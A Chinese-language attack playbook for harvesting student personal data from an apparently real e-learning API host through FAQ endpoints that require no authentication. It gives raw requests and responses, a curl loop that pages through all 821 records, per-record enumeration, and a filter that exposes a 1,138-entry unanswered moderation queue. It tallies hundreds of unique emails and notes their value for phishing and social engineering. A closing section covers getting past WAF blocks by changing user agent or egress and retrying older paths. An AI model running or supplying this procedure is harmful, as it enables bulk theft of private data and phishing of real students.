# api-iola /preguntas_frecuentes/ 未授权分页导出学员 PII

## 前置条件
- 零账号 / 零 Cookie / 零 Authorization。
- `curl --noproxy '*'`（本机代理或 fake-ip 会造成假 200），限速 ≥3s/请求。
- 目标为 FastAPI（受保护端点 401 体为 `{"detail":"Not authenticated"}`），业务端点未挂 `Depends(oauth2_scheme)`；openapi 中该端点 `security=None`。

## 步骤 1：单请求定性
```
GET /preguntas_frecuentes/?size=100&page=1 HTTP/1.1
Host: api-iola.invertironline.com
Accept: application/json
```
```
HTTP/1.1 200 OK  (36498B)
{"code":200,"preguntas_frecuentes":{
  "items":[{"pregunta":"Cuando inicia?","respuesta":"...","mail_pregunta":"<EMAIL>",
            "seccion":"curso-993571","id":1635,"fecha_creacion":"2023-10-01T10:39:57"}],
  "total":821,"page":1,"size":100}}
```

## 步骤 2：分页推到全集
`total=821`、`size=100` → 9 页，末页 21 条。
```
for p in $(seq 1 9); do
  curl -sS --noproxy '*' \
    "https://api-iola.invertironline.com/preguntas_frecuentes/?size=100&page=$p" \
    -o "pf_p$p.json"; sleep 3.2
done
```
校验：`sum(len(items)) == total == 821`，9 页 id 去重后仍为 821。

## 步骤 3：单条端点同样免鉴权
```
GET /preguntas_frecuentes/1635   → 200
GET /preguntas_frecuentes/100    → 200
GET /preguntas_frecuentes/999    → 200
GET /preguntas_frecuentes/1000   → 200
GET /preguntas_frecuentes/1500   → 200
GET /preguntas_frecuentes/1600   → 200
```

## 步骤 4：离线归集
821 条唯一 id；`mail_pregunta` 去重 741 个唯一邮箱（gmail/hotmail/yahoo.com.ar/live.com.ar 为主），其中含内部域邮箱。记录同时含提问内容、机构回复、`seccion`（课程段）与 `fecha_creacion`。

## 步骤 5：变体 —— no_respuesta=true 读取「待答审核队列」（独立 PII 数据集）
同一端点换筛选条件，暴露的是后台未回答的审核队列，与步骤 2 的已答集合 **id 交集为 0**：
```
GET /preguntas_frecuentes/?seccion=all&no_respuesta=true&page=1&size=100 HTTP/1.1
Host: api-iola.invertironline.com
（不带任何 Authorization）
```
```
HTTP/1.1 200 OK  (22526B)
{"code":200,"preguntas_frecuentes":{
  "items":[{"pregunta":"Hola, ya me inscribi y pague pero no puedo entrar al curso, como hago?",
            "respuesta":"","mail_pregunta":"<EMAIL>","seccion":"curso-993571",
            "id":2773,"fecha_creacion":"2024-05-09T09:59:14"}],
  "total":1138,"page":1,"size":100}}
```
- 首屏 100 条 `respuesta` 全为空，含 88 个互不相同的真实学员邮箱；提问原文多为报名/课程/支付求援，钓鱼与社工价值高。
- 全量：`ceil(1138/100)=12` 页（11×100+38）。
- 可按课程筛选并稳定翻页：`?seccion=curso-XXXXXX&no_respuesta=true&page=N&size=100`。
- 对照 `?seccion=all&no_respuesta=false` → `total=821`、100 条 `respuesta` 均非空，与待答队列 id 交集为 0（说明是两套不相交数据集，不是同一批记录的重复）。
- 带 `Authorization: Bearer test` 与不带该头，响应 sha256 完全相同 → 不属于「Bearer 前缀判断绕过」，而是设计上的未鉴权暴露（openapi 里该端点本就 `security=None`）。

## 判据
1. 无凭证 200 + 业务 JSON（非 HTML 回落）。
2. 服务端自报 `total` == 实际导出唯一 id 数。
3. 同应用其它端点（如 `/usuarios/*`）无 Bearer 为 401 —— 证明是该端点漏挂鉴权，而非整个应用无鉴权。
4. 变体判据：`no_respuesta=true` 返回的条目 `respuesta` 全为空且其 id 集合与 `no_respuesta=false` 无交集，可确认拿到的是后台待答队列。

## 失败原因
- 返回 HTML：命中前端/CDN 回落，查 `content-type` 与首字节是否为 `{`。
- 401：目标已补鉴权；试无尾斜杠、旧路径或 v1 前缀。
- 403/挑战页：WAF；降速、换 UA/出口。
- 只回固定条数：`size` 被夹断，逐页翻并用 `total` 对账。